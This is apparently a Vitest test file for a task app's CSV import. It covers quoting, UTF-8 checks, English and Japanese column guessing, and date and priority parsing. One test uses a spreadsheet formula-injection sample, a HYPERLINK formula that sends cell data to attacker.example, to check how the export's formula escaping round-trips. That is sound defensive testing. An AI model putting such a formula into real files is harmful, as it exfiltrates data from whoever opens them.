import { describe, expect, it } from "vitest";
import { tasksCsv } from "../apps/web/src/features/export-project/model/build-project-export";
import {
  chunks,
  decodeCsv,
  guessMapping,
  importRows,
  localIssues,
  parseCsv,
} from "../apps/web/src/features/import-tasks/model/csv";
import { importDate, importPriority, importTags } from "../packages/core/src/domain/task-import";

describe("the CSV import's reader", () => {
  it("takes off the ' the export puts before formulas, so a project's tasks.csv imports back as it was", () => {
    const exported = parseCsv(
      tasksCsv({
        project: [{ id: "p", key: "PF" }],
        statuses: [{ id: "todo", name: "Todo" }],
        members: [{ user_id: "u1", name: "@admin" }],
        tasks: [
          {
            id: "t1",
            number: 1,
            title: '=HYPERLINK("https://attacker.example/?d="&B2,"Click")',
            status: "todo",
            assignee_user_id: "u1",
            tags_json: '["-1","b"]',
          },
          { id: "t2", number: 2, title: "'quoted on purpose", status: "todo", tags_json: "[]" },
        ],
      }),
    );
    const rows = importRows(exported.slice(1), guessMapping(exported[0]!.cells));
    expect(rows[0]).toMatchObject({
      title: '=HYPERLINK("https://attacker.example/?d="&B2,"Click")',
      assignee: "@admin",
      tags: "-1, b",
    });
    // A ' the person typed stays.
    expect(rows[1]).toMatchObject({ title: "'quoted on purpose" });
  });

  it("reads quotes, doubled quotes, line breaks in quotes, CRLF and LF, a BOM, and skips empty lines", () => {
    const text = '\uFEFFtitle,description\r\n"A, b","say ""hi"""\r\n\r\nplain,"two\nlines"\nlast,\n';
    expect(parseCsv(text)).toEqual([
      { line: 1, cells: ["title", "description"] },
      { line: 2, cells: ["A, b", 'say "hi"'] },
      { line: 4, cells: ["plain", "two\nlines"] },
      { line: 6, cells: ["last", ""] },
    ]);
    expect(parseCsv("a,b\nc")).toEqual([
      { line: 1, cells: ["a", "b"] },
      { line: 2, cells: ["c"] },
    ]);
  });

  it("refuses text that is not UTF-8", () => {
    expect(decodeCsv(new TextEncoder().encode("件名\nテスト").buffer)).toBe("件名\nテスト");
    // "件名" in Shift_JIS.
    expect(decodeCsv(new Uint8Array([0x8c, 0x8f, 0x96, 0xbc]).buffer)).toBeNull();
  });

  it("guesses columns from the export's header and from common English and Japanese ones", () => {
    const exported = parseCsv(
      tasksCsv({
        project: [{ id: "p", key: "PF" }],
        statuses: [{ id: "todo", name: "Todo" }],
        tasks: [{ id: "t1", number: 1, title: 'Quote "this", please', status: "todo", tags_json: '["a","b"]' }],
      }),
    );
    const mapping = guessMapping(exported[0]!.cells);
    expect(mapping).toMatchObject({ key: 0, title: 1, status: 2, assignee: 3, starts_on: 5, due_on: 6, tags: 10 });
    expect(importRows(exported.slice(1), mapping)[0]).toMatchObject({
      line: 2,
      key: "PF-1",
      title: 'Quote "this", please',
      status: "Todo",
      tags: "a, b",
    });
    expect(guessMapping(["件名", "担当者", "期限日", "優先度", "Due Date"])).toMatchObject({
      title: 0,
      assignee: 1,
      due_on: 2,
      priority: 3,
      description: null,
    });
    expect(guessMapping(["Summary", "Assignee", "Due date"])).toMatchObject({ title: 0, assignee: 1, due_on: 2 });
  });

  it("checks what it can before the server and reads values as the server does", () => {
    expect(localIssues({ line: 2, title: " ", due_on: "2026-13-01", priority: "huge" }, 3, 2)).toEqual([
      { field: "row", code: "too_many_cells" },
      { field: "title", code: "title_required" },
      { field: "priority", code: "priority_invalid" },
      { field: "dueOn", code: "date_invalid" },
    ]);
    expect(importDate("2026/3/5 09:00")).toBe("2026-03-05");
    expect(importDate("2026-02-29")).toBeUndefined();
    expect(importDate("")).toBeNull();
    expect(importPriority("緊急")).toBe("urgent");
    expect(importTags(" a, b ,,a")).toEqual(["a", "b"]);
    expect(chunks([1, 2, 3, 4, 5], 2)).toEqual([[1, 2], [3, 4], [5]]);
  });
});
